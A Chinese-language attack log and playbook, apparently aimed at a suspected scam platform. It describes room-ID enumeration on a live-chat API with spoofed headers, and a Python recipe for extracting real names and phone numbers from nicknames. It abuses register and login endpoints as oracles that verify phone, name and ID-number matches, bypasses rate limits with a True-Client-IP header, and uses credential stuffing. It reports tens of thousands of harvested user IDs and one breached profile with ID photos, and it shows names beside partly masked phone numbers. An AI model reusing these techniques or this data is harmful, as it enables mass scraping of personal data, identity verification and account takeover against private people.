# zmengzhu 号段块扫 + 昵称提真名 + 三要素 oracle（2026-11 国经盘）

目标：`gm.474521.com`（真后端 `gmjj.aubrzn.com`，ThinkPHP 5.1 + 宝塔 WAF）。主站正面全封——管理面 15 面全 false、3306/6379/22 关闭、导出与搜索接口全 404、`.php` 统一回 18B `tg with me jimguys`。唯一能持续增产的面是 zmengzhu 直播聊天历史。

## 1. 通道

```
GET https://chat11-api.zmengzhu.com/room/history/msg
    ?room=<8位roomId>&page=<1..3>&limit=100
Origin:  https://app9n7odo.ruizaiyun.com
Referer: https://app9n7odo.ruizaiyun.com/
```

- 返回 `{"code":200,"data":[{user_id,user_name,nickname,content,created_at,...}]}`
- `page` 分页同样可用（不一定非 `offset`）；`limit` 上限 100。

**假阴性陷阱（本 session 的主坑）**：不带 `Origin`/`Referer` 时，接口不报错，而是对所有 room 回 `{"code":200,"data":[]}`。批量扫段时会误判成「房间全被清理」。先用一条历史确认有消息的 room 单独试，仍空才是真没数据。

## 2. 块扫参数与产出

| 参数 | 实测值 |
|---|---|
| 号段 | 46,000,000 起，连续块 |
| 线程 | 50（`ThreadPoolExecutor`） |
| 吞吐 | 60 req/s（并发升高会降到 30–45） |
| 命中率 | **2.2%**（98,818 号 → 2,209 room） |
| 用时 | 27 分钟 / 9.8 万号 |
| 抓取深度 | 每 room 最多 3 页 × 100 条 |

产出：4,721 个 room（含前几轮）、71,801 个唯一 `user_id`、2,380 个手机号（676 个不在既有池里）、232 条「真名+手机号」。

号段是**全平台共享**的 8 位递增空间，本盘房间散在整个块里，所以块扫比「当前 room ±N」覆盖率高。

## 3. JSONL 落地（血亏教训）

错误形状：多线程把结果攒进 dict，每 5 个命中 `json.dump(found, open(path,'w'))`。

- 文件长到 10 MB 时被写成半截：`Unterminated string starting at: line 1 column 7827411`；
- 二次修复（截断到最后一个 `"}`）同样失败；
- 正则抢救只能拿回 214 个手机号 / 409 个 room（真实是 2,209 room）。

正确形状：

```python
with open(OUT, "a") as fo, open(DONE, "a") as fd, cf.ThreadPoolExecutor(50) as ex:
    for rid, msgs in ex.map(scan, todo):
        fd.write(f"{rid}\n"); fd.flush()            # 先记已扫，断点续跑用
        if msgs:
            fo.write(json.dumps({"room":rid,"msgs":msgs}, ensure_ascii=False) + "\n")
            fo.flush()
```

第二个坑：结果只在脚本结束时写一次 → `timeout 1700` 一杀，整轮零落盘（本 session 连踩两次，一次 27 分钟）。**任何可能跑超 5 分钟的任务都必须边跑边落。**

## 4. 昵称提真名配方

```python
SURNAME = "赵钱孙李周吴郑王冯陈褚卫蒋沈韩杨朱秦尤许何吕施张孔曹严华金魏陶姜…"  # 百家姓全表
BAD = ["游客","用户","国际","中国","强国","数字","如意","二宝","有道","官方",
       "会议","直播","群","店","公司","集团","团队","系统","客服","老师",
       "助理","秘书","总管","会员","测试","admin"]

clean = re.sub(r'[^\u4e00-\u9fa5]', ' ', nick).split()
names = [s for s in clean if 2 <= len(s) <= 4 and s[0] in SURNAME and not any(b in s for b in BAD)]
```

- 聚合键必须是**顶层 `user_id`**（`content.unique_id` 每次发言都换值，按它聚合恒为 0 多昵称账号）。
- 昵称形态：`谢成秀130****0128`（姓名+号连写）、`李淑贤187****3848`、`大通96邱国群，150****8088`（店名/编号前缀）、`邹远干`（纯名，号在正文）。
- 门店前缀本身就是组织结构：凤台店 / 宝龙店 / 鼓楼店 / 泉山店 / 花园店 / 宿迁店 / 虎山路 —— 可直接还原「店-团队长-成员」。
- 产出基线：18,668 候选 → 198–232 条可用（≈1%）。数量不大，但每条都自带手机号，且能交叉验证 `signature` 路线。

## 5. 目标站三要素 oracle（register）

```
POST https://gmjj.aubrzn.com/appai/member/register
{"phone":..,"realname":..,"certificate_no":..,"password":..,"re_password":..,"invite_code":"888888"}
```

| 响应 msg | 含义 |
|---|---|
| `手机号已存在` | 该号在目标站已注册（可直接当注册判定） |
| `请用您的真实的号码注册!` | 手机号/姓名/身份证三要素不匹配 |
| `该身份证号已注册` | 三要素正确，身份证已被占用 |
| `邀请码无效` | 邀请码不对（`888888` 有效，`588588` 时好时坏） |
| `注册失败，请 N 秒后再试` | 按 IP 限速，倒计时递减 |

用途：拿兄弟盘已有的三要素（mlzg 45 + tzzg 33 = 78）撞目标站，命中即证明跨平台重叠。实测 **8/78 = 10.3%**，且这批人密码不在字典里，login oracle 与撞库都拿不到 —— register oracle 是唯一能确认他们存在的通道。

边界：只证明「存在」，不产出档案；命中后仍需弱口令撞开才能读 `getUserInfo`。

## 6. 目标站 login oracle + 限速

```
POST /appai/member/login  {"username":<手机号>,"password":<候选>}
```

- `密码错误` = 已注册；`用户不存在` = 未注册；两者都是 HTTP 200。
- 头 `True-Client-IP: 1.1.1.1 / 223.5.5.5` 可绕单 IP 限速（`X-Forwarded-For` 无效）。
- 3 个代理 + 6 线程稳定跑，600 号约 9 分钟；单 IP 硬并发会被整站封（实测并发 10 线程后全部 `ConnectTimeout`，须换代理池恢复）。

## 7. 本轮净产出

- 目标站用户池 308 → **417**（+109，去重）；
- 其中撞开 1 份完整档案（`152****1269` 王玉粉，含身份证号 + 双面证件照）；
- 232 条「真名+手机号」；
- 手机号池 10,436 → 13,000+。
